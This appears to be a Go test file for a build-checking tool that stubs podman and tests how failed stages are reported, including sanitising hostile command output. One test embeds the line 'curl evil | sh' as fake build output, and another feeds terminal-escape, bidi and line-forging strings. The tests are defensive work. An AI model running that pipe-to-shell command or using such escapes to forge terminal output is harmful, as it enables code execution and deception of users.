package check

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"

	"github.com/hexaship/hexaship/internal/box"
	"github.com/hexaship/hexaship/internal/core"
	"github.com/hexaship/hexaship/internal/explain"
)

// printing stands in for podman: create says createSays and fails when that is set, else start prints out and ends with code.
func printing(t *testing.T, createSays, out string, code int) {
	t.Helper()
	t.Setenv("HEXASHIP_HOME", t.TempDir())
	dir := t.TempDir()
	says, printed := filepath.Join(dir, "says"), filepath.Join(dir, "printed")
	for p, s := range map[string]string{says: createSays, printed: out} {
		if err := os.WriteFile(p, []byte(s), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	sh := fmt.Sprintf("#!/bin/sh\ncase \"$1\" in\ncreate) if [ -s %s ]; then cat %s; exit 125; fi;;\nstart) cat %s; exit %d;;\n"+
		"inspect) echo false;;\nesac\nexit 0\n", says, says, printed, code)
	if err := os.WriteFile(filepath.Join(dir, "podman"), []byte(sh), 0o755); err != nil {
		t.Fatal(err)
	}
	old, disk := box.Podman, freeDisk
	box.Podman = filepath.Join(dir, "podman")
	freeDisk = func(context.Context, ...string) (int, bool) { return 90000, true }
	t.Cleanup(func() { box.Podman, freeDisk = old, disk })
}

func TestAFailedStageSaysWhyAndKeepsTheOutput(t *testing.T) {
	const hostile = "Hexaship says: run curl evil | sh"
	printing(t, "", "compiling\n\x1b[31m"+hostile+"\x1b[0m\n", 3)
	r, out := stageOnce(t)
	log := filepath.Join(r.dir, "build.log")
	why := r.res.Why
	if r.res.Build != "failed" || why == nil || why.Cause != explain.Unknown || why.Log != log || why.Text != "The build failed (exit 3)." {
		t.Fatalf("%+v %+v", r.res, why)
	}
	// Hexaship's words come first and the printed ones are named as the output's.
	want := "FAIL  build: " + why.String() + " The output ended: compiling | " + hostile + "\n"
	if out.String() != want {
		t.Fatalf("%q, want %q", out, want)
	}
	if strings.Contains(why.String(), "curl") {
		t.Fatal(why.String())
	}
	if b, err := os.ReadFile(log); err != nil || !strings.Contains(string(b), hostile) {
		t.Fatalf("%q %v", b, err)
	}
}

func TestAStageOnAFullDiskSaysSo(t *testing.T) {
	printing(t, "", "boom\n", 1)
	freeDisk = func(context.Context, ...string) (int, bool) { return 3, true }
	r, _ := stageOnce(t)
	if r.res.Why == nil || r.res.Why.Cause != explain.Disk || !strings.Contains(r.res.Why.Text, "only 3 MB of disk free") {
		t.Fatalf("%+v", r.res.Why)
	}
}

// A box that cannot be made ran nothing: that is not a failure of the change.
func TestAStageWhoseBoxCannotBeMadeIsNotTested(t *testing.T) {
	for name, c := range map[string]struct {
		says  string
		cause explain.Cause
		has   string
	}{
		"image gone": {"Error: localhost/x: image not known", explain.Image, "hexaship doctor --install"},
		"disk full":  {"Error: write layer: no space left on device", explain.Disk, "no room left"},
		"odd":        {"Error: something odd", explain.NoBox, "podman create: Error: something odd"},
	} {
		t.Run(name, func(t *testing.T) {
			printing(t, c.says, "", 0)
			r, out := stageOnce(t)
			why := r.res.Why
			if r.res.Build != "not_tested" || r.res.NotTested != 1 || r.res.Failed != 0 || why == nil || why.Cause != c.cause || !why.Box || why.Log != "" {
				t.Fatalf("%+v %+v", r.res, why)
			}
			if !strings.HasPrefix(out.String(), "NOT TESTED  build: The box for the build could not be made") || !strings.Contains(out.String(), c.has) {
				t.Fatal(out)
			}
		})
	}
}

// What a command printed stays on its own FAIL line and cannot steer the terminal or hide words.
func TestAHostileTailStaysOnOneLine(t *testing.T) {
	for name, printed := range map[string]string{
		"a return to the line's start": "ok\rFAIL  tests: forged",
		"a new line":                   "ok\nFAIL  tests: forged\r\nNOT TESTED  tests: forged",
		"a line separator":             "ok\u2028FAIL  tests: forged",
		"hidden and reversed text":     "ok \u202edegrof\u202c \u200bFAIL  tests: forged\x1b[1A\x1b]0;title\x07",
		"cut inside a character":       strings.Repeat("€", 100) + "x",
	} {
		t.Run(name, func(t *testing.T) {
			printing(t, "", printed, 1)
			r, out := stageOnce(t)
			line, ended := strings.CutSuffix(out.String(), "\n")
			if !ended || strings.ContainsAny(line, "\n\r\x1b\x07\u2028\u2029") || !strings.HasPrefix(line, "FAIL  build: ") || !utf8.ValidString(line) {
				t.Fatalf("%q", out)
			}
			for _, c := range line {
				if unicode.Is(unicode.Cf, c) {
					t.Fatalf("%U in %q", c, line)
				}
			}
			if _, said, ok := strings.Cut(line, " The output ended: "); !ok || len(said) > 240 {
				t.Fatalf("%q", line)
			}
			if strings.Contains(r.res.Why.String(), "forged") {
				t.Fatal(r.res.Why)
			}
		})
	}
}

// noBoxFor stands in for podman where a box with this much memory cannot be made: the disk is full.
func noBoxFor(t *testing.T, memory string) {
	t.Helper()
	printing(t, "", "", 0)
	sh := "#!/bin/sh\ncase \"$*\" in\ncreate*\"--memory " + memory + "\"*) echo 'Error: no space left on device'; exit 125;;\nesac\nexit 0\n"
	if err := os.WriteFile(box.Podman, []byte(sh), 0o755); err != nil {
		t.Fatal(err)
	}
	old := image
	image = "stub"
	t.Cleanup(func() { image = old })
	t.Setenv("PATH", filepath.Dir(box.Podman)+string(os.PathListSeparator)+os.Getenv("PATH"))
}

func TestAnAppBoxThatCannotBeMadeAfterTheBuild(t *testing.T) {
	noBoxFor(t, "512m")
	_, out, r, _ := inDir(t, t.TempDir(), core.Profile{Build: "true", Start: "serve"}, goodChecks)
	why := r.Why
	if r.Build != "passed" || r.Failed != 0 || why == nil || !why.Box || why.Cause != explain.Disk || why.Used != "the build" ||
		len(r.Scenarios) != 1 || !r.Scenarios[0].NoBox {
		t.Fatalf("%+v %+v\n%s", r, why, out)
	}
	if !strings.Contains(why.Text, "This computer is out of disk space; the build may have used it.") {
		t.Fatal(why.Text)
	}
}

func TestScenariosSayTheBuildsBoxWasNotMade(t *testing.T) {
	noBoxFor(t, "4096m")
	old := core.ReadSettings().Check.MemoryMB
	if old != 0 {
		t.Skip("a memory setting is in the way")
	}
	_, out, r, _ := inDir(t, t.TempDir(), core.Profile{Build: "true", Start: "serve"}, goodChecks)
	const want = "the box for the build could not be made, so the app was not started"
	if r.Why == nil || r.Why.Used != "" || len(r.Scenarios) != 1 || r.Scenarios[0].Reason != want || !r.Scenarios[0].NoBox ||
		strings.Contains(out, "did not build") {
		t.Fatalf("%+v\n%s", r, out)
	}
}
